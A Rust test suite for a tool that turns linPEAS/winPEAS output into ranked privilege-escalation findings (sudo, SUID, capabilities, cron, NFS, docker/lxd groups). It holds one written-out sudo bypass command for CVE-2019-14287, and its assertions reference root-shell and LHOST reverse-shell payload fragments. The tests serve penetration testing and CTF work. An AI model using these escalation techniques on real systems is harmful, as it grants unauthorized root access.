//! Unit tests ported from the original Python suite (tests/test_modules.py),
//! plus parser/priority/markdown/terminal checks.

use readpeas::model::{ExtractResult, Finding};
use readpeas::modules::{
    capabilities as caps, credentials as creds, cron, docker_group, docker_sock, groups,
    kernel_exploit, ld_preload, logrotate, lxd_group, motd_writable, mysql_udf, nfs, path_hijack,
    pythonpath, screen_exploit, service_binary, ssh_keys, sudo, suid, systemd_service,
    tmux_socket, wildcard_injection, writable_cron, writable_cron_d, writable_exec_script,
    writable_passwd,
};
use readpeas::parser::{detect_os, parse, split_sections, strip_ansi};
use readpeas::priority::{get_primary_commands, select_best, select_top};
use readpeas::terminal::inject_ip_port;
use readpeas::util::{normalize_binary_name, python_repr};
use serde_json::Value;

fn has_cmd(f: &Finding, needle: &str) -> bool {
    f.commands.iter().any(|c| c.contains(needle))
}

// ── parser ────────────────────────────────────────────────────────────────────

#[test]
fn strip_ansi_removes_color_codes() {
    assert_eq!(strip_ansi("\x1b[31mred\x1b[0m plain"), "red plain");
    assert_eq!(strip_ansi("no codes"), "no codes");
}

#[test]
fn detect_os_linux_and_windows() {
    assert_eq!(detect_os("linpeas.sh banner"), "linux");
    assert_eq!(detect_os("WinPEAS v2024"), "windows");
    assert_eq!(detect_os("windows privilege escalation"), "windows");
}

#[test]
fn parser_sub_header_content_preserved() {
    let text = "\u{2554}\u{2550}\u{2550}\u{2550}\u{2550}\u{2550}\u{2550}\u{2550}\u{2550}\u{2550}\u{2550}\u{2563} Main Section\n\
                \u{255a}\u{2550}\u{2550}\u{2550}\u{2550}\u{2550}\u{2550}\u{2550}\u{2550}\u{2550}\u{2550}\u{2563} Sub Section\n\
                Content below sub-header\n\
                More content\n";
    let sections = split_sections(text);
    let content = sections.get("Main Section").expect("Main Section present");
    assert!(content.contains("Content below sub-header"));
    assert!(content.contains("More content"));
    assert!(!content.contains("Sub Section"));
}

#[test]
fn parser_wide_chapter_header() {
    let text = "\u{2554}\u{2550}\u{2550}\u{2550}\u{2550}\u{2550}\u{2563} Chapter Name \u{2560}\u{2550}\u{2550}\u{2550}\u{2550}\u{2550}\u{2557}\nbody line\n";
    let sections = split_sections(text);
    assert!(sections.get("Chapter Name").is_some());
    assert_eq!(sections.get("Chapter Name").unwrap(), "body line");
}

#[test]
fn parse_returns_os_and_sections() {
    let parsed = parse("\x1b[32m\u{2554}\u{2550}\u{2550}\u{2550}\u{2563} My Section\x1b[0m\nhello\n");
    assert_eq!(parsed.os, "linux");
    assert!(parsed.sections.get("My Section").unwrap().contains("hello"));
}

// ── sudo ──────────────────────────────────────────────────────────────────────

#[test]
fn sudo_nopasswd_is_critical() {
    let text = "\nUser ctf may run the following commands:\n    (root) NOPASSWD: /usr/bin/vim\n";
    let findings = sudo::analyze(text);
    assert_eq!(findings.len(), 1);
    let f = &findings[0];
    assert_eq!(f.ftype, "sudo");
    assert_eq!(f.severity, "CRITICAL");
    assert_eq!(f.nopasswd, Some(true));
    assert_eq!(f.full_path.as_deref(), Some("/usr/bin/vim"));
    assert!(!f.commands.is_empty());
}

#[test]
fn sudo_nopasswd_unknown_binary_still_critical() {
    let findings = sudo::analyze("    (root) NOPASSWD: /usr/bin/notabin\n");
    assert_eq!(findings.len(), 1);
    assert_eq!(findings[0].severity, "CRITICAL");
    assert_eq!(findings[0].nopasswd, Some(true));
}

#[test]
fn sudo_password_required_with_gtfobins_is_high() {
    let findings = sudo::analyze("    (root) /usr/bin/find\n");
    assert_eq!(findings.len(), 1);
    let f = &findings[0];
    assert_eq!(f.ftype, "sudo");
    assert_eq!(f.severity, "HIGH");
    assert_eq!(f.nopasswd, Some(false));
    assert!(!f.commands.is_empty());
}

#[test]
fn sudo_password_required_unknown_binary_is_info() {
    let findings = sudo::analyze("    (root) /usr/bin/notabin\n");
    assert_eq!(findings.len(), 1);
    assert_eq!(findings[0].severity, "INFO");
    assert!(findings[0].commands.is_empty());
}

#[test]
fn sudo_user_flag_in_commands() {
    let findings = sudo::analyze(
        "    (will) NOPASSWD: /usr/bin/python3 /home/mat/scripts/will_script.py *\n",
    );
    assert_eq!(findings.len(), 1);
    assert_eq!(findings[0].severity, "CRITICAL");
    assert!(has_cmd(&findings[0], "-u will"));
}

#[test]
fn sudo_python3_normalizes_to_python() {
    let findings = sudo::analyze("    (root) NOPASSWD: /usr/bin/python3\n");
    assert_eq!(findings.len(), 1);
    assert_eq!(findings[0].severity, "CRITICAL");
    assert!(!findings[0].commands.is_empty());
}

#[test]
fn sudo_all_is_critical() {
    let findings = sudo::analyze("    (ALL : ALL) NOPASSWD: ALL\n");
    assert!(findings
        .iter()
        .any(|f| f.binary.as_deref() == Some("ALL") && f.severity == "CRITICAL"));
}

#[test]
fn sudo_all_not_root_nopasswd_triggers_uid_bypass() {
    let text = "Sudo version 1.8.16\nUser gwendoline may run the following commands on\n        year-of-the-rabbit:\n    (ALL, !root) NOPASSWD: /usr/bin/vi /home/gwendoline/user.txt\n";
    let findings = sudo::analyze(text);
    assert_eq!(findings.len(), 1);
    let f = &findings[0];
    assert_eq!(f.ftype, "sudo_not_root_bypass");
    assert_eq!(f.severity, "CRITICAL");
    assert_eq!(f.cve.as_deref(), Some("CVE-2019-14287"));
    assert!(f
        .commands
        .iter()
        .any(|c| c == "sudo -u#-1 /usr/bin/vi /home/gwendoline/user.txt"));
    assert!(!findings.iter().any(|x| x.ftype == "sudo"));
}

#[test]
fn sudo_all_not_root_patched_version_is_info() {
    let text = "Sudo version 1.8.31\n    (ALL, !root) NOPASSWD: /usr/bin/vi /home/gwendoline/user.txt\n";
    let findings = sudo::analyze(text);
    assert_eq!(findings.len(), 1);
    assert_eq!(findings[0].severity, "INFO");
}

#[test]
fn sudo_version_parse_edge() {
    // 1.8.21p2 should parse as (1,8,21,2), which is < (1,8,28,0) → CRITICAL
    let text = "Sudo version 1.8.21p2\n    (ALL, !root) NOPASSWD: /usr/bin/vi\n";
    let findings = sudo::analyze(text);
    assert_eq!(findings[0].severity, "CRITICAL");
}

// ── suid ──────────────────────────────────────────────────────────────────────

#[test]
fn suid_known_binary_standard_path_is_critical() {
    let findings = suid::analyze("-rwsr-xr-x 1 root root 166056 Jan 19 2024 /usr/bin/find\n");
    let f = findings
        .iter()
        .find(|x| x.full_path.as_deref() == Some("/usr/bin/find"))
        .expect("find finding");
    assert_eq!(f.ftype, "suid");
    assert_eq!(f.severity, "CRITICAL");
    assert!(!f.commands.is_empty());
}

#[test]
fn suid_unknown_binary_standard_path_is_high() {
    let findings = suid::analyze("-rwsr-xr-x 1 root root 22912 Mar 23 2022 /usr/bin/notabin\n");
    assert_eq!(findings.len(), 1);
    let f = &findings[0];
    assert_eq!(f.severity, "HIGH");
    assert!(f.note.as_deref().unwrap_or("").contains("Unknown SUID"));
    assert!(!f.commands.is_empty());
}

#[test]
fn suid_known_safe_binary_is_info() {
    let findings = suid::analyze("-rwsr-xr-x 1 root root 44K May 2017 /bin/su\n");
    assert_eq!(findings.len(), 1);
    assert_eq!(findings[0].severity, "INFO");
}

#[test]
fn suid_non_standard_path_is_critical() {
    let findings = suid::analyze("-rwsr-xr-x 1 root root 22912 Mar 23 2022 /opt/custom_suid\n");
    assert_eq!(findings.len(), 1);
    let f = &findings[0];
    assert_eq!(f.severity, "CRITICAL");
    assert_eq!(f.non_standard, Some(true));
    assert!(!f.commands.is_empty());
}

#[test]
fn suid_python_version_normalization() {
    let findings = suid::analyze("-rwsr-xr-x 1 root root 44784 Jan 20 2024 /usr/bin/python3.8\n");
    let f = findings
        .iter()
        .find(|x| x.full_path.as_deref().unwrap_or("").contains("python"))
        .expect("python finding");
    assert_eq!(f.severity, "CRITICAL");
    assert!(!f.commands.is_empty());
}

#[test]
fn suid_sgid_only_not_flagged() {
    let text = "-rwxr-sr-x 1 root shadow 35936 Mar 2021 /usr/bin/unix_chkpwd\n\
                -rwxr-sr-x 1 root tty     19248 Sep 2022 /usr/bin/wall\n\
                -rwxr-sr-x 1 root postdrop 14424 Jan 2021 /usr/sbin/postdrop\n";
    assert!(suid::analyze(text).is_empty());
}

#[test]
fn suid_both_suid_and_sgid_reported() {
    let findings = suid::analyze("-rwsr-sr-x 1 root root 12345 Jan 2024 /opt/custom\n");
    assert_eq!(findings.len(), 1);
    assert_eq!(findings[0].full_path.as_deref(), Some("/opt/custom"));
}

#[test]
fn normalize_binary_candidates() {
    assert_eq!(
        normalize_binary_name("python3.9"),
        vec!["python3.9", "python3", "python"]
    );
    assert_eq!(normalize_binary_name("vim.basic"), vec!["vim.basic", "vim"]);
    assert_eq!(normalize_binary_name("find"), vec!["find"]);
}

// ── capabilities ──────────────────────────────────────────────────────────────

#[test]
fn caps_cap_setuid_is_critical_with_commands() {
    let findings = caps::analyze("/usr/bin/python3.9 = cap_setuid+ep\n");
    assert_eq!(findings.len(), 1);
    let f = &findings[0];
    assert_eq!(f.ftype, "capabilities");
    assert_eq!(f.severity, "CRITICAL");
    assert!(has_cmd(f, "os.setuid(0)"));
    assert!(has_cmd(f, "/usr/bin/python3.9"));
}

#[test]
fn caps_perl_and_ruby_specific_commands() {
    let perl = caps::analyze("/usr/bin/perl = cap_setuid+ep\n");
    assert!(has_cmd(&perl[0], "POSIX::setuid"));
    let ruby = caps::analyze("/usr/bin/ruby = cap_setuid+ep\n");
    assert!(ruby[0].commands.iter().any(|c| c.to_lowercase().contains("setuid")));
}

#[test]
fn caps_non_exploitable_is_info() {
    let findings = caps::analyze("/usr/bin/openssl = cap_net_bind_service+ep\n");
    assert_eq!(findings.len(), 1);
    assert_eq!(findings[0].severity, "INFO");
}

#[test]
fn caps_always_critical() {
    for cap in ["cap_setuid+ep", "cap_setgid+ep", "cap_sys_admin+ep"] {
        let text = format!("/usr/bin/testbin = {cap}\n");
        let findings = caps::analyze(&text);
        assert_eq!(findings[0].severity, "CRITICAL", "cap {cap}");
    }
}

#[test]
fn caps_dac_non_gtfobins_is_high_with_note() {
    let findings = caps::analyze("/usr/bin/somebin = cap_dac_override+ep\n");
    assert_eq!(findings.len(), 1);
    assert_eq!(findings[0].severity, "HIGH");
    assert!(findings[0].note.is_some());
}

#[test]
fn caps_multiple_caps_with_interpreter() {
    let findings = caps::analyze("/usr/bin/python3.8 = cap_setuid,cap_net_bind_service+eip\n");
    assert_eq!(findings.len(), 1);
    assert_eq!(findings[0].severity, "CRITICAL");
    assert!(has_cmd(&findings[0], "os.setuid(0)"));
}

// ── cron / writable_cron ──────────────────────────────────────────────────────

#[test]
fn cron_root_is_high() {
    let findings = cron::analyze("* * * * * root /opt/scripts/backup.sh\n");
    let f = findings
        .iter()
        .find(|x| x.script.as_deref() == Some("/opt/scripts/backup.sh"))
        .expect("cron finding");
    assert_eq!(f.ftype, "cron");
    assert_eq!(f.severity, "HIGH");
    assert_eq!(f.run_as.as_deref(), Some("root"));
    assert!(!f.commands.is_empty());
}

#[test]
fn cron_non_root_is_medium() {
    let findings = cron::analyze("*/5 * * * * www-data /var/scripts/cleanup.py\n");
    let f = findings
        .iter()
        .find(|x| x.script.as_deref() == Some("/var/scripts/cleanup.py"))
        .expect("cron finding");
    assert_eq!(f.severity, "MEDIUM");
    assert_eq!(f.run_as.as_deref(), Some("www-data"));
}

#[test]
fn cron_system_binary_skipped() {
    assert!(cron::analyze("* * * * * root /usr/bin/find /tmp -delete\n").is_empty());
}

#[test]
fn cron_duplicate_script_deduplicated() {
    let findings = cron::analyze(
        "* * * * * root /opt/scripts/backup.sh\n*/10 * * * * root /opt/scripts/backup.sh\n",
    );
    let count = findings
        .iter()
        .filter(|x| x.script.as_deref() == Some("/opt/scripts/backup.sh"))
        .count();
    assert_eq!(count, 1);
}

#[test]
fn writable_cron_root_is_critical() {
    let text = "* * * * * root /etc/scripts/clean_up.sh\n-rwxrwxr-x 1 root staff 512 Jan 1 /etc/scripts/clean_up.sh\n";
    let findings = writable_cron::analyze(text);
    let f = findings
        .iter()
        .find(|x| x.script.as_deref() == Some("/etc/scripts/clean_up.sh"))
        .expect("writable_cron finding");
    assert_eq!(f.ftype, "writable_cron");
    assert_eq!(f.severity, "CRITICAL");
    assert_eq!(f.run_as.as_deref(), Some("root"));
}

#[test]
fn writable_cron_non_root_is_high() {
    let findings =
        writable_cron::analyze("*/5 * * * * www-data /var/scripts/cleanup.py\n/var/scripts/cleanup.py\n");
    let f = findings
        .iter()
        .find(|x| x.script.as_deref() == Some("/var/scripts/cleanup.py"))
        .unwrap();
    assert_eq!(f.severity, "HIGH");
    assert_eq!(f.run_as.as_deref(), Some("www-data"));
}

#[test]
fn writable_cron_non_writable_not_direct() {
    let text = "* * * * * root /usr/local/bin/main_backup.sh\n-rwxr-xr-x 1 root root 256 Dec 1 /usr/local/bin/main_backup.sh\n";
    let findings = writable_cron::analyze(text);
    assert!(!findings
        .iter()
        .any(|f| f.script.as_deref() == Some("/usr/local/bin/main_backup.sh")
            && f.run_as.as_deref() != Some("indirect")));
}

#[test]
fn writable_cron_indirect_path_entry() {
    let text = "* * * * * root /usr/local/bin/main_backup.sh\n-rwxrwxr-x 1 root staff 512 Jan 1 /usr/local/sbin/dev_backup.sh\n";
    let findings = writable_cron::analyze(text);
    let f = findings
        .iter()
        .find(|x| x.script.as_deref() == Some("/usr/local/sbin/dev_backup.sh"))
        .expect("indirect finding");
    assert_eq!(f.severity, "HIGH");
    assert_eq!(f.run_as.as_deref(), Some("indirect"));
    assert_eq!(f.schedule.as_deref(), Some("(cron PATH)"));
}

// ── writable_passwd / path_hijack / groups ────────────────────────────────────

#[test]
fn writable_passwd_critical() {
    let findings = writable_passwd::analyze("-rw-rw-rw- 1 root root 1823 Jan 10 /etc/passwd\n");
    assert_eq!(findings.len(), 1);
    let f = &findings[0];
    assert_eq!(f.ftype, "writable_file");
    assert_eq!(f.severity, "CRITICAL");
    assert_eq!(f.file.as_deref(), Some("/etc/passwd"));
    assert!(!f.commands.is_empty());
}

#[test]
fn writable_shadow_critical() {
    let findings = writable_passwd::analyze("[+] /etc/shadow is writable\n");
    assert!(findings
        .iter()
        .any(|f| f.file.as_deref() == Some("/etc/shadow") && f.severity == "CRITICAL"));
}

#[test]
fn readable_passwd_not_reported() {
    assert!(writable_passwd::analyze("-rw-r--r-- 1 root root 1823 Jan 10 /etc/passwd\n").is_empty());
}

#[test]
fn path_hijack_writable_tmp() {
    let findings = path_hijack::analyze("Writable dir in PATH: /tmp\n");
    assert_eq!(findings.len(), 1);
    let f = &findings[0];
    assert_eq!(f.ftype, "path_hijack");
    assert_eq!(f.severity, "HIGH");
    assert_eq!(f.writable_dir.as_deref(), Some("/tmp"));
    assert!(!f.commands.is_empty());
}

#[test]
fn path_hijack_current_path_tmp() {
    let findings = path_hijack::analyze(
        "Current PATH: /usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin:/tmp\n",
    );
    assert!(findings.iter().any(|f| f.writable_dir.as_deref() == Some("/tmp")));
}

#[test]
fn path_hijack_clean_path_empty() {
    assert!(path_hijack::analyze(
        "Current PATH: /usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin\n"
    )
    .is_empty());
}

#[test]
fn groups_severities() {
    for (group, severity) in [("disk", "CRITICAL"), ("shadow", "CRITICAL"), ("adm", "HIGH"), ("video", "MEDIUM")] {
        let text = format!("uid=1000(user) gid=1000(user) groups=1000(user),999({group})\n");
        let findings = groups::analyze(&text);
        let f = findings
            .iter()
            .find(|x| x.group.as_deref() == Some(group))
            .unwrap_or_else(|| panic!("group {group} not found"));
        assert_eq!(f.severity, severity, "group {group}");
    }
}

#[test]
fn groups_unknown_not_reported() {
    assert!(groups::analyze("uid=1000(user) gid=1000(user) groups=1000(user),42(somegroup)\n").is_empty());
}

// ── groups (lxd / docker) ────────────────────────────────────────────────────

#[test]
fn lxd_group_critical() {
    let findings = lxd_group::analyze("uid=1000(user) gid=1000(user) groups=1000(user),116(lxd)\n");
    assert_eq!(findings.len(), 1);
    let f = &findings[0];
    assert_eq!(f.ftype, "lxd_group");
    assert_eq!(f.severity, "CRITICAL");
    assert_eq!(f.group_name.as_deref(), Some("lxd"));
    assert!(has_cmd(f, "lxc"));
}

#[test]
fn lxc_group_detected() {
    let findings = lxd_group::analyze("uid=1000(user) gid=1000(user) groups=1000(user),999(lxc)\n");
    assert_eq!(findings.len(), 1);
    assert_eq!(findings[0].group_name.as_deref(), Some("lxc"));
}

#[test]
fn docker_group_critical() {
    let findings = docker_group::analyze("uid=1000(user) gid=1000(user) groups=1000(user),998(docker)\n");
    assert_eq!(findings.len(), 1);
    let f = &findings[0];
    assert_eq!(f.ftype, "docker_group");
    assert_eq!(f.severity, "CRITICAL");
    assert!(has_cmd(f, "docker run"));
}

// ── ld_preload / nfs / logrotate ─────────────────────────────────────────────

#[test]
fn ld_preload_nopasswd_critical() {
    let text = "Matching Defaults entries for ctf:\n    env_reset, env_keep+=LD_PRELOAD\n\nUser ctf may run the following commands:\n    (root) NOPASSWD: /usr/sbin/apache2\n";
    let findings = ld_preload::analyze(text);
    assert_eq!(findings.len(), 1);
    let f = &findings[0];
    assert_eq!(f.ftype, "ld_preload");
    assert_eq!(f.severity, "CRITICAL");
    assert_eq!(f.env_var.as_deref(), Some("LD_PRELOAD"));
    assert!(!f.commands.is_empty());
}

#[test]
fn ld_preload_password_required_high() {
    let text = "env_keep+=LD_PRELOAD\n    (root) /usr/sbin/apache2\n";
    let findings = ld_preload::analyze(text);
    assert_eq!(findings.len(), 1);
    assert_eq!(findings[0].severity, "HIGH");
}

#[test]
fn ld_library_path_detected() {
    let text = "env_keep+=LD_LIBRARY_PATH\n    (root) NOPASSWD: /usr/bin/find\n";
    let findings = ld_preload::analyze(text);
    assert_eq!(findings.len(), 1);
    assert_eq!(findings[0].env_var.as_deref(), Some("LD_LIBRARY_PATH"));
    assert_eq!(findings[0].severity, "CRITICAL");
}

#[test]
fn ld_preload_no_env_keep_empty() {
    assert!(ld_preload::analyze("    (root) NOPASSWD: /usr/bin/vim\n").is_empty());
}

#[test]
fn ld_preload_env_keep_without_sudo_empty() {
    assert!(ld_preload::analyze("Matching Defaults entries: env_keep+=LD_PRELOAD\n").is_empty());
}

#[test]
fn nfs_no_root_squash_critical() {
    let findings = nfs::analyze("/tmp *(rw,sync,insecure,no_root_squash,no_subtree_check)\n");
    assert_eq!(findings.len(), 1);
    let f = &findings[0];
    assert_eq!(f.ftype, "nfs");
    assert_eq!(f.severity, "CRITICAL");
    assert_eq!(f.export_path.as_deref(), Some("/tmp"));
    assert!(!f.commands.is_empty());
}

#[test]
fn nfs_exports_prefix_stripped() {
    let findings = nfs::analyze("/etc/exports: /home/user *(rw,no_root_squash)\n");
    assert_eq!(findings.len(), 1);
    assert_eq!(findings[0].export_path.as_deref(), Some("/home/user"));
}

#[test]
fn nfs_root_squash_ignored() {
    assert!(nfs::analyze("/mnt/safe *(rw,root_squash)\n").is_empty());
}

#[test]
fn logrotate_writable_log_high() {
    let findings = logrotate::analyze("/var/log/nginx/access.log\n");
    assert_eq!(findings.len(), 1);
    let f = &findings[0];
    assert_eq!(f.ftype, "logrotate");
    assert_eq!(f.severity, "HIGH");
    assert_eq!(f.log_path.as_deref(), Some("/var/log/nginx/access.log"));
}

#[test]
fn logrotate_skips_metadata_and_writable_prefix() {
    let text = "logrotate 3.14.0\nDefault compress command: /bin/gzip\nWritable: /home/apaar/log\n/var/log/apache2/access.log\n";
    let findings = logrotate::analyze(text);
    assert_eq!(findings.len(), 2);
    let paths: Vec<&str> = findings.iter().filter_map(|f| f.log_path.as_deref()).collect();
    assert!(paths.contains(&"/home/apaar/log"));
    assert!(paths.contains(&"/var/log/apache2/access.log"));
}

// ── credentials ───────────────────────────────────────────────────────────────

#[test]
fn creds_mysql_cli_password() {
    let findings = creds::analyze("/home/mat/.bash_history:mysql -u root -psecretpass\n");
    assert!(findings.iter().any(|f| f.password.as_deref().unwrap_or("").contains("secretpass")));
    let f = findings
        .iter()
        .find(|x| x.password.as_deref().unwrap_or("").contains("secretpass"))
        .unwrap();
    assert_eq!(f.ftype, "credential");
    assert_eq!(f.severity, "HIGH");
    assert!(!f.commands.is_empty());
}

#[test]
fn creds_generic_password_field() {
    let findings = creds::analyze("password = hunter2_real\n");
    assert!(findings.iter().any(|f| f.password.as_deref() == Some("hunter2_real")));
}

#[test]
fn creds_placeholder_skipped() {
    assert!(creds::analyze("password = changeme\n").is_empty());
}

#[test]
fn creds_db_env_password() {
    let findings = creds::analyze("DB_PASSWORD=supersecret99\n");
    assert!(findings.iter().any(|f| f.password.as_deref() == Some("supersecret99")));
}

#[test]
fn creds_comment_line_skipped() {
    assert!(creds::analyze("# password = skipped_value\n").is_empty());
}

#[test]
fn creds_dedup_same_password() {
    let findings = creds::analyze("password = uniquepass123\nDB_PASSWORD=uniquepass123\n");
    let count = findings
        .iter()
        .filter(|f| f.password.as_deref() == Some("uniquepass123"))
        .count();
    assert_eq!(count, 1);
}

#[test]
fn creds_reuse_hint() {
    let findings = creds::analyze("password = hunter2_real\n");
    assert!(findings[0]
        .commands
        .iter()
        .any(|c| c.to_lowercase().contains("credential reuse")));
}

// ── wildcard_injection ───────────────────────────────────────────────────────

#[test]
fn wildcard_tar_in_script_content() {
    let text = "Contents of /home/milesdyson/backups/backup.sh:\n#!/bin/bash\ncd /var/www/html && tar cf /home/milesdyson/backups/backup.tgz *\n";
    let findings = wildcard_injection::analyze(text);
    assert_eq!(findings.len(), 1);
    let f = &findings[0];
    assert_eq!(f.ftype, "wildcard_injection");
    assert_eq!(f.severity, "HIGH");
    assert_eq!(f.script.as_deref(), Some("/home/milesdyson/backups/backup.sh"));
    assert_eq!(f.working_dir.as_deref(), Some("/var/www/html"));
    assert!(has_cmd(f, "checkpoint=1"));
    assert!(has_cmd(f, "checkpoint-action"));
    assert!(has_cmd(f, "rootbash"));
}

#[test]
fn wildcard_tar_without_wildcard_empty() {
    assert!(wildcard_injection::analyze("tar czf /backup.tgz /var/www/html\n").is_empty());
}

// ── motd / tmux / service_binary / ssh_keys / screen / cron_d / exec_script ──

#[test]
fn motd_detected_critical() {
    let findings = motd_writable::analyze("/etc/update-motd.d/00-header\n");
    assert_eq!(findings.len(), 1);
    let f = &findings[0];
    assert_eq!(f.ftype, "motd_writable");
    assert_eq!(f.severity, "CRITICAL");
    assert_eq!(f.motd_path.as_deref(), Some("/etc/update-motd.d/00-header"));
    assert!(has_cmd(f, "rootbash"));
}

#[test]
fn motd_non_motd_empty() {
    assert!(motd_writable::analyze("/var/log/syslog\n/etc/passwd\n").is_empty());
}

#[test]
fn tmux_socket_high_then_critical() {
    let findings = tmux_socket::analyze("root 1423 0.0 tmux new-session -s dev -d -S /.devs/dev_sess\n");
    assert_eq!(findings.len(), 1);
    assert_eq!(findings[0].ftype, "tmux_socket");
    assert_eq!(findings[0].socket_path.as_deref(), Some("/.devs/dev_sess"));
    assert_eq!(findings[0].severity, "HIGH");

    let text = "root 1423 0.0 tmux -S /.devs/dev_sess new-session\nWritable: /.devs/dev_sess\n";
    let findings = tmux_socket::analyze(text);
    assert_eq!(findings.len(), 1);
    assert_eq!(findings[0].severity, "CRITICAL");
    assert!(has_cmd(&findings[0], "attach"));
}

#[test]
fn service_binary_detected() {
    let text = "/lib/systemd/system/nagios.service is calling this writable executable: /usr/local/nagios/bin/npcd\n";
    let findings = service_binary::analyze(text);
    assert_eq!(findings.len(), 1);
    let f = &findings[0];
    assert_eq!(f.ftype, "service_binary");
    assert_eq!(f.severity, "HIGH");
    assert_eq!(f.binary_path.as_deref(), Some("/usr/local/nagios/bin/npcd"));
    assert!(has_cmd(f, "LHOST"));
}

#[test]
fn ssh_keys_basic_and_encryption_states() {
    let f1 = ssh_keys::analyze("/opt/id_rsa.bak\n");
    assert_eq!(f1.len(), 1);
    assert_eq!(f1[0].severity, "HIGH");
    assert_eq!(f1[0].key_path.as_deref(), Some("/opt/id_rsa.bak"));
    assert_eq!(f1[0].encrypted, Some(Value::Null));

    let f2 = ssh_keys::analyze("-----BEGIN RSA PRIVATE KEY-----\n/opt/id_rsa\n");
    assert_eq!(f2.len(), 1);
    assert_eq!(f2[0].severity, "CRITICAL");
    assert_eq!(f2[0].encrypted, Some(Value::Bool(false)));

    let f3 = ssh_keys::analyze("-----BEGIN ENCRYPTED PRIVATE KEY-----\n/opt/id_rsa\n");
    assert_eq!(f3[0].severity, "HIGH");
    assert_eq!(f3[0].encrypted, Some(Value::Bool(true)));
}

#[test]
fn ssh_keys_non_key_paths_empty() {
    assert!(ssh_keys::analyze("/var/log/auth.log\n/etc/passwd\n").is_empty());
}

#[test]
fn screen_450_detected() {
    let findings = screen_exploit::analyze("-rwsr-xr-x 1 root root 1564400 Nov 2017 /bin/screen-4.5.0\n");
    assert_eq!(findings.len(), 1);
    let f = &findings[0];
    assert_eq!(f.ftype, "screen_exploit");
    assert_eq!(f.severity, "CRITICAL");
    assert_eq!(f.binary_path.as_deref(), Some("/bin/screen-4.5.0"));
    assert!(has_cmd(f, "libhax"));
    assert!(has_cmd(f, "rootshell"));
}

#[test]
fn screen_non_vulnerable_empty() {
    assert!(screen_exploit::analyze("-rwsr-xr-x 1 root root 1234 Jan 2023 /usr/bin/screen\n").is_empty());
}

#[test]
fn writable_cron_d_critical() {
    let findings = writable_cron_d::analyze("-rw-rw-rw- 1 root root 120 Jan 2024 /etc/cron.d/backup\n");
    assert_eq!(findings.len(), 1);
    let f = &findings[0];
    assert_eq!(f.ftype, "writable_cron_d");
    assert_eq!(f.severity, "CRITICAL");
    assert_eq!(f.cron_path.as_deref(), Some("/etc/cron.d/backup"));
    assert!(has_cmd(f, "LHOST"));
}

#[test]
fn writable_cron_d_bare_and_nonwritable() {
    let f = writable_cron_d::analyze("/etc/cron.d/malicious\n");
    assert_eq!(f.len(), 1);
    assert!(writable_cron_d::analyze("-rw-r--r-- 1 root root 120 Jan 2024 /etc/cron.d/backup\n").is_empty());
    let f2 = writable_cron_d::analyze("/etc/cron.daily/logrotate\n");
    assert_eq!(f2.len(), 1);
    assert!(f2[0].cron_path.as_deref().unwrap().contains("/etc/cron.daily/"));
}

#[test]
fn writable_exec_script_cases() {
    // cross-referenced → HIGH
    let f = writable_exec_script::analyze(
        "Group users:\n/opt/cube/cube.sh\n\n2018-03-11+23:25:44 /opt/cube/cube.sh\n",
    );
    assert_eq!(f.len(), 1);
    assert_eq!(f[0].ftype, "writable_exec_script");
    assert_eq!(f[0].severity, "HIGH");
    assert_eq!(f[0].script_path.as_deref(), Some("/opt/cube/cube.sh"));
    assert!(has_cmd(&f[0], "grep"));
    assert!(has_cmd(&f[0], "LHOST"));

    // strong-signal dir alone → HIGH
    let f = writable_exec_script::analyze("/opt/cube/cube.sh\n");
    assert_eq!(f.len(), 1);
    assert_eq!(f[0].severity, "HIGH");

    // non-strong dir → MEDIUM
    let f = writable_exec_script::analyze("/var/lib/app/run.sh\n");
    assert_eq!(f.len(), 1);
    assert_eq!(f[0].severity, "MEDIUM");

    // only in exec section → nothing
    assert!(writable_exec_script::analyze("2018-03-11+23:25:44 /opt/cube/cube.sh\n").is_empty());

    // excluded dirs
    assert!(writable_exec_script::analyze("/home/user/script.sh\n2018-03-11+20:27:48 /home/user/script.sh\n").is_empty());
    assert!(writable_exec_script::analyze("/etc/update-motd.d/00-header\n2018-03-11+20:27:48 /etc/update-motd.d/00-header\n").is_empty());

    // nanosecond timestamp
    let f = writable_exec_script::analyze("/opt/cube/cube.sh\n2018-03-11+23:25:44.6493940440 /opt/cube/cube.sh\n");
    assert_eq!(f.len(), 1);
    assert_eq!(f[0].severity, "HIGH");

    // ls -l writable line
    let f = writable_exec_script::analyze(
        "-rwxrwxr-x 1 root users 512 Jan 2024 /srv/startup.sh\n2018-03-11+12:00:00 /srv/startup.sh\n",
    );
    assert_eq!(f.len(), 1);
}

// ── mysql_udf / docker_sock / systemd / pythonpath ───────────────────────────

#[test]
fn mysql_udf_detection() {
    assert_eq!(mysql_udf::analyze("root 987 0.0 0.4 /usr/sbin/mysqld --user=root\n").len(), 1);
    assert_eq!(mysql_udf::analyze("User: root\nPassword:\n").len(), 1);
    assert!(mysql_udf::analyze("mysql 500 0.0 0.4 /usr/sbin/mysqld\n").is_empty());
}

#[test]
fn docker_sock_detection() {
    let text = "/var/run/docker.sock\n  └─(Read Write Execute )\n  └─(Owned by root)\n  └─High risk: root-owned and writable Unix socket\n";
    assert_eq!(docker_sock::analyze(text).len(), 1);
    assert!(docker_sock::analyze("/var/run/docker.sock\n  └─(Read )\n  └─(Owned by root)\n").is_empty());
    assert_eq!(docker_sock::analyze("srw-rw-rw- 1 root docker 0 Jan 10 /var/run/docker.sock\n").len(), 1);
}

#[test]
fn systemd_service_writable_detection() {
    let text = "-rwxrwxrwx 1 root root 512 Mar  5  2024 /etc/systemd/system/webapp.service\n\
                -rw-r--r-- 1 root root 256 Jan 10 12:00 /etc/systemd/system/ssh.service\n\
                -rwxrwxrwx 1 root root 128 Jan 10 12:00 /lib/systemd/system/backup.timer\n";
    let findings = systemd_service::analyze(text);
    assert_eq!(findings.len(), 2);
    assert!(findings.iter().any(|f| f.service_path.as_deref() == Some("/etc/systemd/system/webapp.service")));
    assert!(findings.iter().any(|f| f.service_path.as_deref() == Some("/lib/systemd/system/backup.timer")));
}

#[test]
fn pythonpath_setenv_detection() {
    let text = "    (root) SETENV: NOPASSWD: /usr/bin/python3 /home/hazel/hasher.py\n\
                (root) NOPASSWD: /usr/bin/vim\n\
                (root) SETENV: /usr/bin/python3 /opt/monitor.py\n";
    let findings = pythonpath::analyze(text);
    assert_eq!(findings.len(), 2);
    assert_eq!(findings[0].severity, "CRITICAL");
    assert_eq!(findings[0].script.as_deref(), Some("/home/hazel/hasher.py"));
    assert_eq!(findings[1].severity, "HIGH");
}

